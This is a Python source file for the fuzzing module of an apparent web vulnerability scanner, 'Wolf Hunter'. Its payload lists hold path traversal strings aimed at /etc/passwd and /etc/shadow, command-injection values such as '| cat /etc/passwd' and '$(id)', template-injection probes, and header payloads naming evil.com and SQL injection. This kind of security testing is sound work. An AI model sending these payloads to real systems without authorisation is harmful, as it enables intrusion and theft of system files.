#!/usr/bin/env python3
"""
Wolf Hunter - Fuzzer Module
Parameter, header, path, and file upload fuzzing with anomaly detection.
"""

import re
import time
import requests
from datetime import datetime
from urllib.parse import urlparse, parse_qs, urlencode
from rich.console import Console
from rich.panel import Panel

console = Console()

FUZZ_PAYLOADS = {
    "special_chars": ["'", '"', "<", ">", "{", "}", "|", "\\", ";", "&", "$", "`", "!", "@", "#", "~", "^"],
    "long_strings": ["A" * 1000, "A" * 5000, "A" * 10000],
    "null_bytes": ["%00", "\x00", "%0a", "%0d", "\n", "\r\n"],
    "format_strings": ["%s" * 10, "%x" * 10, "%n" * 5, "%d" * 10, "{0}" * 10],
    "path_traversal": [
        "../../../etc/passwd", "..\\..\\..\\windows\\system.ini",
        "....//....//....//etc/passwd", "..%2f..%2f..%2fetc%2fpasswd",
        "..%252f..%252f..%252fetc%252fpasswd", "/etc/passwd%00",
        "....//....//....//etc/shadow",
        "..\\..\\..\\..\\windows\\win.ini",
    ],
    "command_injection": [
        "; ls", "| cat /etc/passwd", "$(id)", "`id`",
        "& dir", "|| whoami", "%0aid", ";cat /etc/passwd",
    ],
    "template_injection": [
        "{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}",
        "{{''.__class__}}", "${T(java.lang.Runtime)}",
    ],
}


class Fuzzer:
    """Fuzz testing for parameters, headers, paths, and file uploads."""

    def __init__(self, target, config, result_store, tool_executor):
        self.target = target
        self.config = config
        self.results = result_store
        self.executor = tool_executor
        self.findings = []
        self.target_info = config.get("target_info", {})
        self.url = self.target_info.get("url", target)
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update({"User-Agent": "WolfHunter/1.0"})
        self.baseline_length = 0
        self.baseline_status = 0

    def run(self):
        console.print(Panel("[bold cyan]🔨 Running Fuzz Testing[/]", border_style="cyan"))
        self._establish_baseline()
        self._fuzz_parameters()
        self._fuzz_headers()
        self._fuzz_paths()
        if self.executor.is_available("wfuzz"):
            self._run_wfuzz()
        self.results.add_findings(self.findings)
        console.print(f"  [green]✓ Fuzzing complete: {len(self.findings)} finding(s)[/]")
        return self.findings

    def _add_finding(self, title, severity, description, evidence="", remediation="", owasp="", tool="Fuzzer", endpoint="", cvss=0.0, cve=""):
        self.findings.append({
            "title": title, "severity": severity, "description": description,
            "evidence": evidence, "remediation": remediation, "owasp_category": owasp,
            "tool_used": tool, "module": "Fuzzer", "cvss_score": cvss,
            "cve_id": cve, "endpoint": endpoint or self.url, "timestamp": datetime.now().isoformat(),
        })

    def _establish_baseline(self):
        """Get baseline response for anomaly detection."""
        try:
            resp = self.session.get(self.url, timeout=10)
            self.baseline_length = len(resp.text)
            self.baseline_status = resp.status_code
        except Exception:
            pass

    def _is_anomaly(self, resp):
        """Detect if response is anomalous compared to baseline."""
        if resp.status_code == 500:
            return True, "Server Error (500)"
        if resp.status_code != self.baseline_status and resp.status_code not in (301, 302, 304, 404):
            return True, f"Unexpected status: {resp.status_code}"
        if self.baseline_length > 0:
            diff = abs(len(resp.text) - self.baseline_length) / max(self.baseline_length, 1)
            if diff > 0.5:
                return True, f"Response size anomaly: {len(resp.text)} vs baseline {self.baseline_length}"
        # Check for error indicators
        body_lower = resp.text.lower()
        error_keywords = ["error", "exception", "traceback", "fatal", "warning", "syntax",
                          "stack trace", "undefined", "null reference"]
        for kw in error_keywords:
            if kw in body_lower and kw not in requests.get(self.url, timeout=5, verify=False).text.lower():
                return True, f"Error keyword detected: {kw}"
        return False, ""

    def _fuzz_parameters(self):
        """Fuzz all discovered parameters with various payload types."""
        forms = self.results.get_data("forms", [])
        all_paths = self.results.get_data("all_paths", [])

        # Collect testable parameters from URLs
        params_to_test = []
        for path in all_paths[:10]:
            full_url = path if path.startswith("http") else self.url + path
            if "?" in full_url:
                parsed = urlparse(full_url)
                params = parse_qs(parsed.query)
                for pname in params:
                    params_to_test.append({"url": full_url, "param": pname, "method": "GET"})

        # From forms
        for form in forms[:5]:
            for inp in form["inputs"]:
                if inp["type"] not in ("submit", "button"):
                    params_to_test.append({"url": form["action"], "param": inp["name"],
                                            "method": form["method"], "form": form})

        for pt in params_to_test[:10]:
            # Test path traversal
            for payload in FUZZ_PAYLOADS["path_traversal"][:4]:
                try:
                    if pt["method"] == "GET":
                        parsed = urlparse(pt["url"])
                        params = parse_qs(parsed.query)
                        params[pt["param"]] = [payload]
                        test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode({k: v[0] for k, v in params.items()})}"
                        resp = self.session.get(test_url, timeout=10)
                    else:
                        data = {i["name"]: i.get("value", "test") for i in pt.get("form", {}).get("inputs", [])}
                        data[pt["param"]] = payload
                        resp = self.session.post(pt["url"], data=data, timeout=10)

                    if any(indicator in resp.text for indicator in ["root:x:", "root:*:", "[boot loader]", "[extensions]"]):
                        self._add_finding(
                            f"Path Traversal on '{pt['param']}'", "critical",
                            f"Local file inclusion via path traversal on parameter '{pt['param']}'.",
                            evidence=f"Payload: {payload}\nResponse contains system file content.",
                            remediation="Validate file paths. Use a whitelist of allowed paths. Never use user input in file operations.",
                            owasp="A01:2021 - Broken Access Control", cvss=9.0,
                            endpoint=pt["url"],
                        )
                        break
                except Exception:
                    continue

            # Test template injection
            for payload in FUZZ_PAYLOADS["template_injection"][:3]:
                try:
                    if pt["method"] == "GET":
                        parsed = urlparse(pt["url"])
                        params = parse_qs(parsed.query)
                        params[pt["param"]] = [payload]
                        test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode({k: v[0] for k, v in params.items()})}"
                        resp = self.session.get(test_url, timeout=10)
                    else:
                        data = {i["name"]: i.get("value", "test") for i in pt.get("form", {}).get("inputs", [])}
                        data[pt["param"]] = payload
                        resp = self.session.post(pt["url"], data=data, timeout=10)

                    if "49" in resp.text and payload in ["{{7*7}}", "${7*7}"]:
                        self._add_finding(
                            f"Server-Side Template Injection on '{pt['param']}'", "critical",
                            f"SSTI detected — template expression {payload} evaluated to 49.",
                            evidence=f"Payload: {payload}\n'49' found in response",
                            remediation="Never pass user input directly to template engines. Use sandboxed rendering.",
                            owasp="A03:2021 - Injection", cvss=9.5, endpoint=pt["url"],
                        )
                        break
                except Exception:
                    continue

    def _fuzz_headers(self):
        """Fuzz HTTP headers for injection vulnerabilities."""
        headers_to_test = {
            "X-Forwarded-For": ["127.0.0.1", "admin", "' OR 1=1--", "{{7*7}}"],
            "X-Forwarded-Host": ["evil.com", "localhost", "127.0.0.1"],
            "Referer": ["https://evil.com", "javascript:alert(1)", "' OR 1=1--"],
            "X-Custom-IP-Authorization": ["127.0.0.1"],
            "X-Original-URL": ["/admin"],
            "X-Rewrite-URL": ["/admin"],
        }
        for header, payloads in headers_to_test.items():
            for payload in payloads:
                try:
                    resp = self.session.get(self.url, timeout=10, headers={header: payload})
                    is_anom, reason = self._is_anomaly(resp)
                    if is_anom:
                        self._add_finding(
                            f"Header Injection Anomaly: {header}", "medium",
                            f"Anomalous response when fuzzing {header} header with '{payload}': {reason}",
                            evidence=f"Header: {header}: {payload}\nAnomaly: {reason}\nStatus: {resp.status_code}",
                            remediation=f"Validate and sanitize the {header} header server-side.",
                            owasp="A03:2021 - Injection", cvss=5.0,
                        )
                        break
                except Exception:
                    continue

    def _fuzz_paths(self):
        """Fuzz URL paths for traversal and injection."""
        for payload in FUZZ_PAYLOADS["path_traversal"]:
            try:
                test_url = f"{self.url}/{payload}"
                resp = self.session.get(test_url, timeout=10)
                if any(indicator in resp.text for indicator in ["root:x:", "[boot loader]"]):
                    self._add_finding(
                        "Path Traversal via URL Path", "critical",
                        f"Path traversal successful with payload in URL path.",
                        evidence=f"URL: {test_url}",
                        remediation="Configure web server to prevent directory traversal. Use chroot or sandboxing.",
                        owasp="A01:2021 - Broken Access Control", cvss=9.0, endpoint=test_url,
                    )
                    break
            except Exception:
                continue

    def _run_wfuzz(self):
        """Run wfuzz for automated fuzzing.

        Uses --hc 404 (hide 404s), 50 threads, and -L (follow redirects). In deep
        mode a larger SecLists wordlist is preferred, falling back to dirb/common.txt
        if it isn't present so the run never breaks on a missing path.
        """
        import os
        mode = self.config.get("scan_mode", "standard")
        fuzz_url = self.url.rstrip("/") + "/FUZZ"

        common = "/usr/share/wordlists/dirb/common.txt"
        wordlist = common
        if mode == "deep":
            for candidate in [
                "/usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt",
                "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt",
                "/usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt",
            ]:
                if os.path.exists(candidate):
                    wordlist = candidate
                    break
            else:
                wordlist = common  # fallback to common.txt

        args = ["-u", fuzz_url, "-w", wordlist, "--hc", "404", "-t", "50", "-L"]
        timeout = {"quick": 180, "standard": 300, "deep": 900}.get(mode, 300)
        rc, stdout, _ = self.executor.run_tool("wfuzz", args, timeout=timeout)
        if rc in (0, None) and stdout:
            self.results.add_data("wfuzz_output", stdout)
